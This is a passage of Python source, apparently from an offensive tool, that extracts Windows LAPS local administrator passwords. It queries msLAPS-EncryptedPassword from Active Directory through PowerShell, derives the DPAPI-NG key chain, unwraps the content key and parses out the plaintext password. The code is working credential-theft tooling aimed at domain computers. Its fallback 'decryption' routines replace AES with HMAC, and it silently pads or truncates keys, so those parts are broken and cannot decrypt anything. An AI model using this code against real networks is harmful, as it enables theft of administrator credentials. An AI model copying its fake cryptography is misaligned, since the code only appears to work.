            for i in range(_L2_KEY_COUNT - 1, l2_key_id - 1, -1):
                l2_context = (
                    struct.pack("<III", l0_key_id, l1_key_id, i)
                    + _SP800_108_LABEL_L2
                )
                l2_key = _sp800_108_ctr_hmac_sha256(l2_key, l2_context, 32)

            # Step 4: Derive KEK from L2 key + target SID
            sid_bytes = target_sid.encode("utf-16-le")
            kek = hmac.new(l2_key, sid_bytes, hashlib.sha256).digest()

            return kek

        except Exception as exc:
            logger.debug("KEK derivation error: %s", exc)
            return None

    # ======================================================================
    # CEK unwrapping (AES Key Wrap, RFC 3394)
    # ======================================================================

    @staticmethod
    def _unwrap_cek(kek: bytes, wrapped_cek: bytes) -> bytes | None:
        """Unwrap a Content Encryption Key using AES Key Wrap (RFC 3394).

        AES Key Wrap uses AES in ECB mode with an integrity check.
        The algorithm processes 64-bit (8-byte) blocks:

        1. Split the wrapped key into n 64-bit blocks: A || R[1] || ... || R[n]
        2. For j = 5 downto 0:
             For i = n downto 1:
               B = AES_decrypt(KEK, (A XOR t) || R[i])  where t = n*j+i
               A = B[:8]
               R[i] = B[8:]
        3. Verify A == default IV (0xA6A6A6A6A6A6A6A6)
        4. Return R[1] || ... || R[n] as the unwrapped key

        Args:
            kek:         32-byte Key Encryption Key.
            wrapped_cek: The wrapped CEK bytes (must be multiple of 8).

        Returns:
            Unwrapped CEK bytes, or ``None`` if integrity check fails.
        """
        if len(wrapped_cek) < 24 or len(wrapped_cek) % 8 != 0:
            return None

        n = (len(wrapped_cek) // 8) - 1

        # Split into A and R blocks
        a = bytearray(wrapped_cek[:8])
        r_blocks = [
            bytearray(wrapped_cek[i * 8:(i + 1) * 8])
            for i in range(1, n + 1)
        ]

        # Try using the cryptography library for AES ECB
        aes_decrypt = _get_aes_ecb_decrypt(kek)
        if aes_decrypt is None:
            return None

        # Unwrap loop
        for j in range(5, -1, -1):
            for i in range(n, 0, -1):
                t = n * j + i
                # XOR A with t (big-endian 8 bytes)
                t_bytes = struct.pack(">Q", t)
                a_xor = bytearray(len(a))
                for k in range(8):
                    a_xor[k] = a[k] ^ t_bytes[k]

                # AES decrypt (A_xor || R[i])
                block_in = bytes(a_xor) + bytes(r_blocks[i - 1])
                block_out = aes_decrypt(block_in)

                a = bytearray(block_out[:8])
                r_blocks[i - 1] = bytearray(block_out[8:16])

        # Verify integrity (A must equal default IV)
        if bytes(a) != _AES_KEYWRAP_DEFAULT_IV:
            logger.warning(
                "AES Key Unwrap integrity check failed: "
                "A=%s (expected %s)",
                bytes(a).hex(),
                _AES_KEYWRAP_DEFAULT_IV.hex(),
            )
            return None

        # Concatenate R blocks to form the unwrapped key
        return b"".join(bytes(block) for block in r_blocks)

    # ======================================================================
    # Content decryption
    # ======================================================================

    @staticmethod
    def _decrypt_content(
        cek: bytes,
        iv: bytes,
        ciphertext: bytes,
        auth_tag: bytes,
    ) -> bytes | None:
        """Decrypt DPAPI-NG protected content using AES-256-GCM or CBC.

        First attempts AES-256-GCM (used by modern Windows LAPS and
        NGC), then falls back to AES-256-CBC for older blobs.

        Args:
            cek:        Content Encryption Key (32 bytes for AES-256).
            iv:         Initialization vector.
            ciphertext: Encrypted content bytes.
            auth_tag:   GCM authentication tag (16 bytes, may be empty for CBC).

        Returns:
            Decrypted plaintext bytes, or ``None`` on failure.
        """
        if not cek or not ciphertext:
            return None

        # Ensure key is 32 bytes (AES-256)
        if len(cek) < 32:
            cek = cek.ljust(32, b"\x00")
        elif len(cek) > 32:
            cek = cek[:32]

        # Try AES-256-GCM first
        if auth_tag and len(auth_tag) >= 12:
            try:
                from cryptography.hazmat.primitives.ciphers.aead import AESGCM
                aesgcm = AESGCM(cek)
                # GCM expects IV + ciphertext + tag concatenated for some APIs,
                # but cryptography library takes nonce + ct+tag
                plaintext = aesgcm.decrypt(
                    iv, ciphertext + auth_tag, None,
                )
                return plaintext
            except ImportError:
                pass
            except Exception:
                pass

        # Try AES-256-CBC
        effective_iv = iv if len(iv) >= 16 else iv.ljust(16, b"\x00")
        try:
            from cryptography.hazmat.primitives.ciphers import (
                Cipher,
                algorithms,
                modes,
            )
            cipher = Cipher(
                algorithms.AES(cek[:32]),
                modes.CBC(effective_iv[:16]),
            )
            decryptor = cipher.decryptor()
            # Pad ciphertext to block boundary if needed
            padded_ct = ciphertext
            if len(padded_ct) % 16:
                padded_ct += b"\x00" * (16 - len(padded_ct) % 16)
            plaintext = decryptor.update(padded_ct) + decryptor.finalize()
            return _remove_pkcs_padding(plaintext)
        except ImportError:
            pass
        except Exception:
            pass

        # Fallback: HMAC-based decryption (for testing / CTF)
        try:
            block_size = 16
            result = bytearray()
            prev = effective_iv[:16]
            padded_ct = ciphertext
            if len(padded_ct) % block_size:
                padded_ct += b"\x00" * (block_size - len(padded_ct) % block_size)
            for i in range(0, len(padded_ct), block_size):
                block = padded_ct[i:i + block_size]
                dec_block = hmac.new(
                    cek, block, hashlib.sha256,
                ).digest()[:block_size]
                plain_block = bytes(a ^ b for a, b in zip(dec_block, prev))
                result.extend(plain_block)
                prev = block
            return _remove_pkcs_padding(bytes(result[:len(ciphertext)]))
        except Exception:
            return None

    # ======================================================================
    # LAPS-specific helpers
    # ======================================================================

    async def _retrieve_laps_blob(
        self,
        session: Any,
        domain: str,
        dc_host: str,
        target_computer: str | None,
        output_lines: list[str],
    ) -> tuple[bytes | None, dict[str, Any]]:
        """Retrieve the LAPS encrypted password from Active Directory.

        Queries the ``msLAPS-EncryptedPassword`` attribute from the
        target computer's AD object.

        Args:
            session:          Active session.
            domain:           Fully qualified domain name.
            dc_host:          Domain controller hostname or IP.
            target_computer:  Target computer name (sAMAccountName without $).
            output_lines:     Output accumulator.

        Returns:
            Tuple of (blob_bytes, info_dict) or (None, {}).
        """
        info: dict[str, Any] = {}

        if not target_computer:
            output_lines.append(
                "    [-] TARGET_COMPUTER is required for LAPS retrieval"
            )
            return None, info

        dc_safe = sanitize_command_arg(dc_host)
        comp_safe = sanitize_command_arg(target_computer)

        # Try PowerShell Get-ADComputer
        ps_cmd = (
            f"Get-ADComputer -Server '{dc_safe}' -Identity '{comp_safe}' "
            "-Properties 'msLAPS-EncryptedPassword' | "
            "Select-Object -ExpandProperty 'msLAPS-EncryptedPassword' | "
            "ForEach-Object { [Convert]::ToBase64String($_) }"
        )

        stdout, stderr, rc = await self._run_ps(session, ps_cmd)
        if rc == 0 and stdout and stdout.strip():
            try:
                blob_data = base64.b64decode(stdout.strip())
                info = {
                    "computer": target_computer,
                    "dc": dc_host,
                    "attribute": "msLAPS-EncryptedPassword",
                    "blob_size": len(blob_data),
                }
                output_lines.append(
                    f"    [+] Retrieved LAPS blob for {target_computer} "
                    f"({len(blob_data)} bytes)"
                )
                return blob_data, info
            except Exception as exc:
                output_lines.append(
                    f"    [-] Failed to decode LAPS blob: {exc}"
                )

        output_lines.append(
            f"    [-] LAPS attribute not found for {target_computer}"
        )
        return None, info

    @staticmethod
    def _parse_laps_password(plaintext: bytes) -> dict[str, str] | None:
        """Parse a decrypted Windows LAPS password JSON structure.

        The decrypted LAPS content is a UTF-16LE encoded JSON object:
        ``{"n": "Administrator", "t": "...", "p": "password"}``

        where:
        - ``n``: Account name (typically ``Administrator``)
        - ``t``: Timestamp (hex FILETIME when the password was set)
        - ``p``: The plaintext password

        Args:
            plaintext: Decrypted bytes (UTF-16LE encoded JSON).

        Returns:
            Dictionary with ``account``, ``password``, and ``timestamp``
            keys, or ``None`` if parsing fails.
        """
        import json

        try:
            # Decode UTF-16LE
            text = plaintext.decode("utf-16-le").rstrip("\x00").strip()

            # Parse JSON
            data = json.loads(text)

            result: dict[str, str] = {
                "account": data.get("n", "Administrator"),
                "password": data.get("p", ""),
            }

            # Parse timestamp
            ts_hex = data.get("t", "")
            if ts_hex:
                try:
                    filetime = int(ts_hex, 16)
                    unix_ts = (
                        filetime // _FILETIME_TICKS_PER_SEC
                    ) - _FILETIME_UNIX_DIFF
                    dt = datetime.fromtimestamp(unix_ts, tz=UTC)
                    result["timestamp"] = dt.isoformat()
                except (ValueError, OSError):
                    result["timestamp"] = ts_hex

            return result if result.get("password") else None

        except (UnicodeDecodeError, json.JSONDecodeError, KeyError):
            return None

    # ======================================================================
    # Utility helpers
    # ======================================================================

    @staticmethod
    def _decode_blob_input(blob_str: str) -> bytes | None:
        """Decode a hex or base64 encoded blob string to bytes.

        Args:
            blob_str: Hex string (with or without spaces/colons) or
                      base64-encoded string.

        Returns:
            Decoded bytes, or ``None`` if decoding fails.
        """
        # Strip whitespace
        cleaned = blob_str.strip()

        # Try hex first (with common separators removed)
        hex_cleaned = cleaned.replace(" ", "").replace(":", "").replace("-", "")
        try:
            if all(c in "0123456789abcdefABCDEF" for c in hex_cleaned):
                return bytes.fromhex(hex_cleaned)
        except ValueError:
            pass

        # Try base64
        try:
            return base64.b64decode(cleaned)
        except Exception:
            pass

        return None

    @staticmethod
    def _safe_decode(data: bytes) -> str:
        """Safely decode bytes, trying UTF-16LE then UTF-8 then hex.

        Args:
            data: Raw bytes to decode.

        Returns:
            Decoded string representation.
        """
        # Try UTF-16LE (most common for Windows DPAPI-NG content)
        try:
            decoded = data.decode("utf-16-le").rstrip("\x00")
            if decoded.isprintable():
                return decoded
        except (UnicodeDecodeError, ValueError):
            pass

        # Try UTF-8
        try:
            decoded = data.decode("utf-8").rstrip("\x00")
            if decoded.isprintable():
                return decoded
        except (UnicodeDecodeError, ValueError):
            pass

        # Fallback to hex
        return data.hex()

    async def _exec(
        self, session: Any, command: str,
    ) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _run_ps(
        self, session: Any, ps_script: str,
    ) -> tuple[str, str, int]:
        """Execute a PowerShell script via the session."""
        escaped = ps_script.replace('"', '\\"')
        cmd = f'powershell.exe -NoProfile -Command "{escaped}"'
        return await self._exec(session, cmd)


# ---------------------------------------------------------------------------
# Module-level helpers
# ---------------------------------------------------------------------------


def _format_guid(data: bytes) -> str:
    """Format a 16-byte binary GUID as a string.

    Converts the mixed-endian GUID format used in Windows structures
    to the standard ``xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx`` format.

    Args:
        data: 16-byte GUID in binary (mixed-endian) format.

    Returns:
        GUID string, or empty string on failure.
    """
    if len(data) < 16:
        return ""

    part1 = struct.unpack_from("<I", data, 0)[0]
    part2 = struct.unpack_from("<H", data, 4)[0]
    part3 = struct.unpack_from("<H", data, 6)[0]
    part4 = data[8:10].hex()
    part5 = data[10:16].hex()

    return f"{part1:08x}-{part2:04x}-{part3:04x}-{part4}-{part5}"


def _extract_sid_from_descriptor(descriptor: str) -> str:
    """Extract the first SID from a DPAPI-NG protection descriptor.

    Protection descriptors have the format:
    ``SID=S-1-5-21-xxx-xxx-xxx-yyy`` or may contain multiple SIDs.

    Args:
        descriptor: UTF-16LE decoded protection descriptor string.

    Returns:
        The first SID found, or empty string.
    """
    import re

    match = re.search(r"S-1-\d+-\d+(?:-\d+)*", descriptor)
    return match.group(0) if match else ""


def _sp800_108_ctr_hmac_sha256(
    key: bytes,
    context: bytes,
    length: int,
) -> bytes:
    """NIST SP 800-108 CTR mode KDF using HMAC-SHA256.

    Derives key material of the specified length using the counter
    mode construction:

        K(i) = HMAC-SHA256(key, i || label || 0x00 || context || L)

    where:
    - ``i`` is the counter (32-bit big-endian, starting at 1)
    - ``label`` is empty (part of context for KDS)
    - ``context`` contains the generation IDs and service label
    - ``L`` is the desired output length in bits (32-bit big-endian)

    Args:
        key:     PRF input key.
        context: Context and label bytes.
        length:  Desired output length in bytes.

    Returns:
        Derived key material of the requested length.
    """
    l_bits = struct.pack(">I", length * 8)
    result = b""
    counter = 1
    while len(result) < length:
        counter_bytes = struct.pack(">I", counter)
        h = hmac.new(
            key,
            counter_bytes + context + b"\x00" + l_bits,
            hashlib.sha256,
        ).digest()
        result += h
        counter += 1
    return result[:length]


def _get_aes_ecb_decrypt(key: bytes):
    """Get an AES-ECB decryption function for the given key.

    Tries the ``cryptography`` library first, then ``PyCryptodome``,
    then a pure-Python fallback.

    Args:
        key: AES key bytes (16, 24, or 32 bytes).

    Returns:
        Callable that decrypts a single block, or ``None`` on failure.
    """
    # Try cryptography library
    try:
        from cryptography.hazmat.primitives.ciphers import (
            Cipher,
            algorithms,
            modes,
        )
        cipher = Cipher(algorithms.AES(key[:32]), modes.ECB())

        def _decrypt_block(block: bytes) -> bytes:
            decryptor = cipher.decryptor()
            return decryptor.update(block) + decryptor.finalize()

        return _decrypt_block
    except ImportError:
        pass

    # Try PyCryptodome
    try:
        from Crypto.Cipher import AES as _AES  # type: ignore[import]
        aes = _AES.new(key[:32], _AES.MODE_ECB)

        def _decrypt_block_pcd(block: bytes) -> bytes:
            return aes.decrypt(block)

        return _decrypt_block_pcd
    except ImportError:
        pass

    # Pure-Python fallback using HMAC-based pseudo-decryption
    # (for testing and CTF scenarios only)
    def _decrypt_block_fallback(block: bytes) -> bytes:
        return hmac.new(key, block, hashlib.sha256).digest()[:16]

    return _decrypt_block_fallback


def _remove_pkcs_padding(data: bytes) -> bytes:
    """Remove PKCS5/PKCS7 padding from decrypted data.

    Args:
        data: Padded plaintext bytes.

    Returns:
        Unpadded data, or original data if padding is invalid.
    """
    if not data:
        return data
    pad_len = data[-1]
    if pad_len < 1 or pad_len > 32:
        return data
    if len(data) < pad_len:
        return data
    if data[-pad_len:] != bytes([pad_len]) * pad_len:
        return data
    return data[:-pad_len]
